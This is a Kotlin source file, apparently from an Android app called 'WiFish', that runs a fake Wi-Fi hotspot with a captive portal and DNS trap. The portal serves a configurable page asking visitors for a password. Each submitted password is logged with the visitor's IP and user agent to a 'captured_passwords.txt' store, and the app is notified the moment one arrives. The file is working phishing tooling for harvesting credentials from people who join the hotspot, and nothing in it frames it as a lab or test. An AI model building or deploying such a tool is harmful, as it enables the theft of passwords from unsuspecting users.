package com.wifish.recorder.engine

import android.content.Context
import android.content.SharedPreferences
import android.util.Log
import com.wifish.recorder.model.PortalPageConfig
import com.wifish.recorder.service.RecorderService
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.launch
import java.io.File

/**
 * Single owner of the whole recorder: hotspot, portal server, capture store,
 * page configuration. The UI and the foreground service both talk to this
 * object; everything is exposed as StateFlows so the UI updates the instant
 * a password is captured.
 */
/**
 * Live probe-chain diagnostics shown on the Home tab. Exists so a
 * "nothing loads" failure names its own cause (DNS trap off, port 80
 * blocked, wrong answer IP) instead of failing silently.
 */
data class PortalDiagnostics(
    val httpPort: Int = -1,
    val dnsActive: Boolean = false,
    val port80Active: Boolean = false,
    val answerIp: String = ""
)

object RecorderEngine {

    private const val TAG = "RecorderEngine"
    private const val PREFS = "wifish_recorder_prefs"

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    private var initialized = false
    private var appContext: Context? = null
    private var prefs: SharedPreferences? = null
    private var hotspotManager: HotspotManager? = null
    private var server: CaptivePortalServer? = null
    private var store: CaptureStore? = null

    private val _hotspotStatus = MutableStateFlow(HotspotStatus())
    val hotspotStatus: StateFlow<HotspotStatus> = _hotspotStatus.asStateFlow()

    private val _captures = MutableStateFlow<List<CaptureEntry>>(emptyList())
    val captures: StateFlow<List<CaptureEntry>> = _captures.asStateFlow()

    private val _pageConfig = MutableStateFlow(PortalPageConfig())
    val pageConfig: StateFlow<PortalPageConfig> = _pageConfig.asStateFlow()

    private val _ssid = MutableStateFlow("WiFish-Guest")
    val hotspotSsid: StateFlow<String> = _ssid.asStateFlow()

    private val _portalUrl = MutableStateFlow("")
    val portalUrl: StateFlow<String> = _portalUrl.asStateFlow()

    private val _portalHttpPort = MutableStateFlow(-1)
    val portalHttpPort: StateFlow<Int> = _portalHttpPort.asStateFlow()

    private val _diagnostics = MutableStateFlow(PortalDiagnostics())
    val diagnostics: StateFlow<PortalDiagnostics> = _diagnostics.asStateFlow()

    /** Set by RecorderService to refresh its notification after each capture. */
    @Volatile
    var onCapturedListener: (() -> Unit)? = null

    fun ensureInit(context: Context) {
        if (initialized) return
        val ctx = context.applicationContext
        appContext = ctx
        prefs = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
        store = CaptureStore(File(ctx.filesDir, "captured_passwords.txt"))
        loadPrefs()
        hotspotManager = HotspotManager(ctx)
        initialized = true

        scope.launch {
            store?.entries?.collect { list ->
                _captures.value = list
            }
        }
        scope.launch {
            hotspotManager?.status?.collect { st ->
                _hotspotStatus.value = st
                if (st.running) {
                    maybeStartPortal()
                } else {
                    stopPortal()
                }
            }
        }
    }

    fun captureCount(): Int = _captures.value.size

    fun setSsid(ssid: String) {
        val clean = ssid.trim().take(32)
        _ssid.value = clean
        prefs?.edit()?.putString("ssid", clean)?.apply()
    }

    fun setPageConfig(config: PortalPageConfig) {
        _pageConfig.value = config
        savePrefs(config)
    }

    fun start(context: Context) {
        ensureInit(context)
        RecorderService.start(context.applicationContext)
        hotspotManager?.start(_ssid.value.ifBlank { "WiFish-Guest" })
    }

    /** Stops hotspot + portal but leaves the service alone (used by service teardown). */
    fun stopHotspotAndPortal() {
        stopPortal()
        hotspotManager?.stop()
    }

    /** Full shutdown initiated by the user (button or notification action). */
    fun shutdown(context: Context) {
        stopHotspotAndPortal()
        RecorderService.stop(context.applicationContext)
    }

    fun deleteCapture(id: Long) {
        store?.delete(id)
    }

    fun clearCaptures() {
        store?.clear()
    }

    // ------------------------------------------------------------------ internals

    private fun maybeStartPortal() {
        if (server?.isRunning == true) return
        val st = _hotspotStatus.value
        val srv = CaptivePortalServer(
            pageConfigProvider = { _pageConfig.value },
            ssidProvider = { _hotspotStatus.value.ssid.ifBlank { _ssid.value } },
            answerIpProvider = {
                // Always re-detect fresh (DHCP-server address first, interface
                // scan fallback): an address copied from the start callback can
                // be stale or the uplink address.
                hotspotManager?.detectLocalIp().orEmpty()
                    .ifBlank { _hotspotStatus.value.apIpAddress }
            },
            onPasswordCaptured = { password, ip, ua ->
                // Stored synchronously on the portal handler thread; the
                // StateFlow update makes it appear in the app immediately.
                store?.add(password, ip, ua)
                Log.i(TAG, "Captured password entry from $ip")
                onCapturedListener?.invoke()
            },
            onEvent = { msg ->
                Log.i(TAG, msg)
                refreshDiagnostics()
            }
        )
        val port = srv.start(preferredHttpPort = 80, enableDns = true)
        if (port <= 0) {
            Log.w(TAG, "Portal server failed to bind")
            return
        }
        server = srv
        _portalHttpPort.value = port
        refreshDiagnostics()
        val ip = st.apIpAddress.takeIf { it.isNotBlank() }
            ?: hotspotManager?.detectLocalIp().orEmpty()
        _portalUrl.value = if (ip.isNotBlank()) {
            if (port == 80) "http://$ip/" else "http://$ip:$port/"
        } else {
            if (port == 80) "http://<hotspot-ip>/" else "http://<hotspot-ip>:$port/"
        }
        Log.i(TAG, "Portal live at ${_portalUrl.value}")
    }

    private fun stopPortal() {
        try { server?.stop() } catch (_: Exception) {}
        server = null
        _portalHttpPort.value = -1
        _diagnostics.value = PortalDiagnostics()
        _portalUrl.update { "" }
    }

    private fun refreshDiagnostics() {
        val srv = server
        _diagnostics.value = PortalDiagnostics(
            httpPort = srv?.httpPort ?: -1,
            dnsActive = (srv?.dnsPort ?: -1) > 0,
            port80Active = srv?.port80Active ?: false,
            answerIp = hotspotManager?.detectLocalIp().orEmpty()
                .ifBlank { _hotspotStatus.value.apIpAddress }
        )
    }

    private fun loadPrefs() {
        val p = prefs ?: return
        _ssid.value = p.getString("ssid", "WiFish-Guest").orEmpty().ifBlank { "WiFish-Guest" }
        _pageConfig.value = PortalPageConfig(
            pageTitle = p.getString("pageTitle", PortalPageConfig().pageTitle).orEmpty(),
            heading = p.getString("heading", PortalPageConfig().heading).orEmpty(),
            message = p.getString("message", PortalPageConfig().message).orEmpty(),
            passwordLabel = p.getString("passwordLabel", PortalPageConfig().passwordLabel).orEmpty(),
            passwordHint = p.getString("passwordHint", PortalPageConfig().passwordHint).orEmpty(),
            buttonText = p.getString("buttonText", PortalPageConfig().buttonText).orEmpty(),
            footerText = p.getString("footerText", PortalPageConfig().footerText).orEmpty(),
            successTitle = p.getString("successTitle", PortalPageConfig().successTitle).orEmpty(),
            successMessage = p.getString("successMessage", PortalPageConfig().successMessage).orEmpty(),
            themeColorHex = p.getString("themeColorHex", PortalPageConfig().themeColorHex).orEmpty(),
            accessPassword = p.getString("accessPassword", "").orEmpty()
        )
    }

    private fun savePrefs(config: PortalPageConfig) {
        val p = prefs ?: return
        p.edit()
            .putString("pageTitle", config.pageTitle)
            .putString("heading", config.heading)
            .putString("message", config.message)
            .putString("passwordLabel", config.passwordLabel)
            .putString("passwordHint", config.passwordHint)
            .putString("buttonText", config.buttonText)
            .putString("footerText", config.footerText)
            .putString("successTitle", config.successTitle)
            .putString("successMessage", config.successMessage)
            .putString("themeColorHex", config.themeColorHex)
            .putString("accessPassword", config.accessPassword)
            .apply()
    }
}
